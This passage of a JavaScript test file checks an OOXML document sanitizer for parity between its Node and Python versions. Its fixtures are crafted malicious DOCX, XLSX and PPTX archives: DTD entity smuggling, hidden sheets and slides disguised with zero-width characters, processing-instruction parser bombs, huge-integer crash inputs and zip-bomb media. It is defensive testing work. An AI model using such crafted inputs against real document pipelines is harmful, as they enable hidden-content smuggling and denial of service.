    assert.equal(lfhAud.signals.is_encrypted, true);
    assert.notEqual(lfhAud.risk_level, 'clean');

    // [R3-P0-01, R3-P0-02, R3-P1-02] PI "??&#x200B;>>" DTD smuggling, 25-layer nested entity fusion, and cross-deleted-element "]]>"
    const deepNested = '&#x20'.repeat(25) + '&#x200B;' + '0B;'.repeat(24) + '2E;';
    const r3Docx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
      'word/document.xml':
        '<?xml version="1.0" encoding="UTF-8"?>' +
        '<?mso-info ??&#x200B;>><!DOCTYPE w:document [<!ENTITY smuggled "xxe">]><?x ?>' +
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>' +
        `<w:p>]]<w:commentRangeStart w:id="1"/>><w:r><w:t>Safe ${deepNested} Text</w:t></w:r></w:p>` +
        '</w:body></w:document>',
    });
    const r3Node = sanitizeOoxmlBuffer(r3Docx);
    assert.equal(r3Node.ok, true);
    assert.equal(r3Node.before_vs_after.verified_clean, true);
    const r3In = path.join(tmpDir, 'r3.docx');
    const r3OutNode = path.join(tmpDir, 'r3.node.docx');
    const r3OutPy = path.join(tmpDir, 'r3.py.docx');
    fs.writeFileSync(r3In, r3Docx);
    fs.writeFileSync(r3OutNode, r3Node.sanitized_buffer);
    const r3Py = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', r3In, '--out', r3OutPy, '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.equal(r3Py.before_vs_after.verified_clean, true);
    assert.deepStrictEqual(r3Py.operations_applied, r3Node.operations_applied);
    for (const p of [r3OutNode, r3OutPy]) {
      execFileSync(
        'python3',
        [
          '-c',
          'import sys, zipfile, xml.etree.ElementTree as ET\nwith zipfile.ZipFile(sys.argv[1]) as zf:\n  for n in zf.namelist():\n    if n.endswith((".xml",".rels")): ET.fromstring(zf.read(n))',
          p,
        ],
        { stdio: 'pipe' }
      );
    }

    // [R3-P1-01] 5000-digit <c t="s"><v> in XLSX must NOT crash Python 3.11+ int() conversion limit
    const bigDigitXlsx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '<Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>' +
        '<Override PartName="/xl/comments1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.comments+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
      'xl/_rels/workbook.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>' +
        '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>' +
        '</Relationships>',
      'xl/workbook.xml':
        '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>',
      'xl/worksheets/sheet1.xml':
        `<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="s"><v>${'9'.repeat(5000)}</v></c><c r="B1" t="s"><v>${'0'.repeat(5000)}1</v></c></row></sheetData></worksheet>`,
      'xl/sharedStrings.xml':
        '<?xml version="1.0" encoding="UTF-8"?><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="2" uniqueCount="2"><si><t>UNUSED_0</t></si><si><t>KEPT_1</t></si></sst>',
      'xl/comments1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><comments xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><commentList><comment ref="A1"><text><t>c</t></text></comment></commentList></comments>',
    });
    const bdIn = path.join(tmpDir, 'bigdigit.xlsx');
    fs.writeFileSync(bdIn, bigDigitXlsx);
    const bdNode = sanitizeOoxmlBuffer(bigDigitXlsx);
    const bdPy = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', bdIn, '--dry-run', '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.equal(bdNode.before_vs_after.verified_clean, true);
    assert.equal(bdPy.before_vs_after.verified_clean, true);
    assert.deepStrictEqual(bdPy.operations_applied, bdNode.operations_applied);

    // [R4-P0-01..03, R4-P1-01..02] Unclosed PI fail-closed, 40K PI linear scaling, state="very&#x200B;Hidden" / show="&#x200B;0" ordering,
    // xl/workbook.xml Step 6b "]]>" coalescing Expat check, and 5000-zero / empty localSheetId+activeTab exact SHA-256 parity
    const unclosedPiDocx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
      'word/document.xml':
        '<?xml version="1.0" encoding="UTF-8"?><?unclosed_pi <w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:del><w:r><w:delText>SECRET</w:delText></w:r></w:del></w:p></w:body></w:document>',
    });
    const unclosedNode = sanitizeOoxmlBuffer(unclosedPiDocx);
    assert.equal(unclosedNode.ok, false);
    assert.equal(unclosedNode.error_code, 'UNSAFE_ARCHIVE');
    const unclosedIn = path.join(tmpDir, 'unclosed-pi.docx');
    fs.writeFileSync(unclosedIn, unclosedPiDocx);
    let unclosedPyOut = '';
    try {
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', unclosedIn, '--dry-run', '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      });
    } catch (err) {
      unclosedPyOut = err.stdout ? err.stdout.toString('utf8') : '';
    }
    const unclosedPy = JSON.parse(unclosedPyOut);
    assert.equal(unclosedPy.ok, false);
    assert.equal(unclosedPy.error_code, 'UNSAFE_ARCHIVE');

    // [R4-P0-02] 40,000-pair PI ???&#x200B;>>> must run in strict O(N) (< 1500ms) in Node
    const k40 = 40000;
    const piBombDocx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
      'word/document.xml':
        `<?xml version="1.0" encoding="UTF-8" ${'?'.repeat(k40)}&#x200B;${'>'.repeat(k40)}?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>LinearOK</w:t></w:r></w:p></w:body></w:document>`,
    });
    const tPi0 = Date.now();
    const piBombRes = sanitizeOoxmlBuffer(piBombDocx);
    const piBombMs = Date.now() - tPi0;
    assert.equal(piBombRes.ok, true);
    assert.ok(piBombMs < 1500, `Expected O(N) PI sanitization < 1500ms, got ${piBombMs}ms`);

    // [R4-P0-03, R4-P1-01, R4-P1-02] Stealth state="very&#x200B;Hidden", workbook "]]>" coalescing, 5000-zero & empty localSheetId/activeTab
    const r4Xlsx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
      'xl/_rels/workbook.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>' +
        '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>' +
        '</Relationships>',
      'xl/workbook.xml':
        '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
        `<bookViews><workbookView activeTab="${'0'.repeat(5000)}1"/></bookViews>` +
        '<sheets>]]<sheet name="HiddenSmuggle" sheetId="1" state="very&#x200B;Hidden" r:id="rId1"/>><sheet name="Public" sheetId="2" r:id="rId2"/></sheets>' +
        `<definedNames><definedName name="DropMe" localSheetId="${'0'.repeat(5000)}0">HiddenSmuggle!$A$1</definedName>` +
        `<definedName name="RemapMe" localSheetId="${'0'.repeat(5000)}1">Public!$A$1</definedName>` +
        '<definedName name="KeepEmpty" localSheetId="">Public!$A$2</definedName></definedNames></workbook>',
      'xl/worksheets/sheet1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>SECRET_SHEET</t></is></c></row></sheetData></worksheet>',
      'xl/worksheets/sheet2.xml':
        '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>PUBLIC_OK</t></is></c></row></sheetData></worksheet>',
    });
    const r4In = path.join(tmpDir, 'r4.xlsx');
    const r4NodeOut = path.join(tmpDir, 'r4-node.xlsx');
    const r4PyOut = path.join(tmpDir, 'r4-py.xlsx');
    fs.writeFileSync(r4In, r4Xlsx);
    const r4Node = sanitizeOoxmlBuffer(r4Xlsx);
    assert.equal(r4Node.ok, true);
    assert.equal(r4Node.before_vs_after.verified_clean, true);
    assert.equal(r4Node.operations_applied.hiddenSheetsRemoved, 1);
    assert.equal(r4Node.operations_applied.orphanedDefinedNamesPruned, 1);
    fs.writeFileSync(r4NodeOut, r4Node.sanitized_buffer);
    const r4Py = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', r4In, '--out', r4PyOut, '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.equal(r4Py.before_vs_after.verified_clean, true);
    assert.deepStrictEqual(r4Py.operations_applied, r4Node.operations_applied);
    assert.deepStrictEqual(r4Py.parts_removed, r4Node.parts_removed);
    assert.deepStrictEqual(r4Py.parts_modified, r4Node.parts_modified);
    // Verify Expat well-formedness AND exact byte-for-byte uncompressed entry parity (independent of OS zlib DEFLATE implementation)
    execFileSync(
      'python3',
      [
        '-c',
        'import sys, zipfile, xml.etree.ElementTree as ET\n' +
          'def load(p):\n' +
          '  out = {}\n' +
          '  with zipfile.ZipFile(p) as zf:\n' +
          '    for n in sorted(zf.namelist()):\n' +
          '      raw = zf.read(n)\n' +
          '      if n.endswith((".xml",".rels")): ET.fromstring(raw)\n' +
          '      out[n] = raw\n' +
          '  return out\n' +
          'a, b = load(sys.argv[1]), load(sys.argv[2])\n' +
          'assert a == b, f"Uncompressed entry mismatch: {set(a)^set(b)}"\n',
        r4NodeOut,
        r4PyOut,
      ],
      { stdio: 'pipe' }
    );

    // [R4-P0-03] PPTX show="&#x200B;0" hidden slide stealth bypass
    const r4Pptx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>' +
        '<Override PartName="/ppt/slides/slide1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/>' +
        '<Override PartName="/ppt/slides/slide2.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/></Relationships>',
      'ppt/_rels/presentation.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/>' +
        '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide2.xml"/>' +
        '</Relationships>',
      'ppt/presentation.xml':
        '<?xml version="1.0" encoding="UTF-8"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:sldIdLst><p:sldId id="256" r:id="rId1"/><p:sldId id="257" r:id="rId2"/></p:sldIdLst></p:presentation>',
      'ppt/slides/slide1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>VISIBLE</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>',
      'ppt/slides/slide2.xml':
        '<?xml version="1.0" encoding="UTF-8"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" show="&#x200B;0"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>SECRET_SLIDE</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>',
    });
    const r4PptIn = path.join(tmpDir, 'r4.pptx');
    const r4PptNodeOut = path.join(tmpDir, 'r4-node.pptx');
    const r4PptPyOut = path.join(tmpDir, 'r4-py.pptx');
    fs.writeFileSync(r4PptIn, r4Pptx);
    const r4PptNode = sanitizeOoxmlBuffer(r4Pptx);
    fs.writeFileSync(r4PptNodeOut, r4PptNode.sanitized_buffer);
    const r4PptPy = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', r4PptIn, '--out', r4PptPyOut, '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.equal(r4PptNode.before_vs_after.verified_clean, true);
    assert.equal(r4PptNode.operations_applied.hiddenSlidesRemoved, 1);
    assert.deepStrictEqual(r4PptPy.operations_applied, r4PptNode.operations_applied);
    execFileSync(
      'python3',
      [
        '-c',
        'import sys, zipfile, xml.etree.ElementTree as ET\n' +
          'def load(p):\n' +
          '  out = {}\n' +
          '  with zipfile.ZipFile(p) as zf:\n' +
          '    for n in sorted(zf.namelist()):\n' +
          '      raw = zf.read(n)\n' +
          '      if n.endswith((".xml",".rels")): ET.fromstring(raw)\n' +
          '      out[n] = raw\n' +
          '  return out\n' +
          'assert load(sys.argv[1]) == load(sys.argv[2])\n',
        r4PptNodeOut,
        r4PptPyOut,
      ],
      { stdio: 'pipe' }
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Wave 27.1 P0-1 & P1-7 hardening: compressible >64 KiB .png media does not STORED-explode and default accept_all emits caution warning (Node === Python)', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sophon-w271-'));
  try {
    const zeroPng = Buffer.alloc(2 * 1024 * 1024, 0);
    const bombDocx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Default Extension="png" ContentType="image/png"/>' +
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
      'word/document.xml':
        '<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>' +
        '<w:p><w:r><w:t>Keep</w:t></w:r><w:del w:id="1" w:author="Bob"><w:r><w:delText>Old</w:delText></w:r></w:del></w:p>' +
        '</w:body></w:document>',
      'word/media/image1.png': zeroPng,
      'word/media/image2.png': zeroPng,
      'word/media/image3.png': zeroPng,
      'word/media/image4.png': zeroPng,
    });
    assert.ok(bombDocx.length < 32 * 1024, `Input test DOCX should be small, got ${bombDocx.length}`);

    const nodeRes = sanitizeOoxmlBuffer(bombDocx);
    assert.equal(nodeRes.ok, true);
    assert.equal(nodeRes.before_vs_after.verified_clean, true);
    assert.ok(nodeRes.bytes_after < 64 * 1024, `Output MUST remain compressed (<64 KiB), got ${nodeRes.bytes_after}`);
    assert.ok(
      nodeRes.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      'Default accept_all resolving tracked revisions must emit explicit review warning'
    );

    const explicitRes = sanitizeOoxmlBuffer(bombDocx, { redline_mode: 'accept_all' });
    assert.equal(
      explicitRes.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      false,
      'Explicit redline_mode="accept_all" should not emit implicit-default warning'
    );

    const inPath = path.join(tmpDir, 'bomb.docx');
    fs.writeFileSync(inPath, bombDocx);
    const pyRes = JSON.parse(
      execFileSync(
        'python3',
        ['-c', 'import json, sys; from sophon_pdf_audit.ooxml_sanitize import sanitize_ooxml_bytes; r = sanitize_ooxml_bytes(open(sys.argv[1],"rb").read()); r.pop("sanitized_bytes",None); print(json.dumps(r))', inPath],
        { cwd: path.join(REPO_ROOT, 'python'), encoding: 'utf8' }
      )
    );
    assert.equal(pyRes.ok, true);
    assert.equal(pyRes.before_vs_after.verified_clean, true);
    assert.ok(pyRes.bytes_after < 64 * 1024, `Python output MUST remain compressed (<64 KiB), got ${pyRes.bytes_after}`);
    assert.ok(
      pyRes.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      'Python default accept_all must emit identical review warning'
    );

    // [P1-1] Verify caution warning also fires through real Node CLI, Python CLI, and MCP handleRpc when redline_mode is omitted
    const cliDefault = JSON.parse(
      execFileSync(process.execPath, [CLI_PATH, inPath, '--dry-run', '--json'], { encoding: 'utf8' })
    );
    assert.ok(
      cliDefault.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      'Node CLI omitting --redline-mode must emit default accept_all caution warning'
    );
    const cliExplicit = JSON.parse(
      execFileSync(process.execPath, [CLI_PATH, inPath, '--dry-run', '--redline-mode', 'accept_all', '--json'], { encoding: 'utf8' })
    );
    assert.equal(
      cliExplicit.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      false,
      'Node CLI explicit --redline-mode accept_all must not emit implicit-default warning'
    );

    const pyCliDefault = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', inPath, '--dry-run', '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.ok(
      pyCliDefault.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      'Python CLI omitting --redline-mode must emit default accept_all caution warning'
    );
    const pyCliExplicit = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', inPath, '--dry-run', '--redline-mode', 'accept_all', '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.equal(
      pyCliExplicit.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      false,
      'Python CLI explicit --redline-mode accept_all must not emit implicit-default warning'
    );

    const mcpDefault = handleJsonRpc(
      {
        jsonrpc: '2.0',
        id: 77,
        method: 'tools/call',
        params: { name: 'sanitize_ooxml_for_sharing', arguments: { ooxml_base64: bombDocx.toString('base64'), dry_run: true } },
      },
      { transport: 'stdio' }
    );
    assert.ok(
      mcpDefault.result.structuredContent.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      'MCP tools/call omitting redline_mode must emit default accept_all caution warning'
    );
    const mcpExplicit = handleJsonRpc(
      {
        jsonrpc: '2.0',
        id: 78,
        method: 'tools/call',
        params: {
          name: 'sanitize_ooxml_for_sharing',
          arguments: { ooxml_base64: bombDocx.toString('base64'), dry_run: true, redline_mode: 'accept_all' },
        },
      },
      { transport: 'stdio' }
    );
    assert.equal(
      mcpExplicit.result.structuredContent.warnings.some((w) => /default redline_mode="accept_all"/i.test(w)),
      false,
      'MCP tools/call explicit redline_mode=accept_all must not emit implicit-default warning'
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
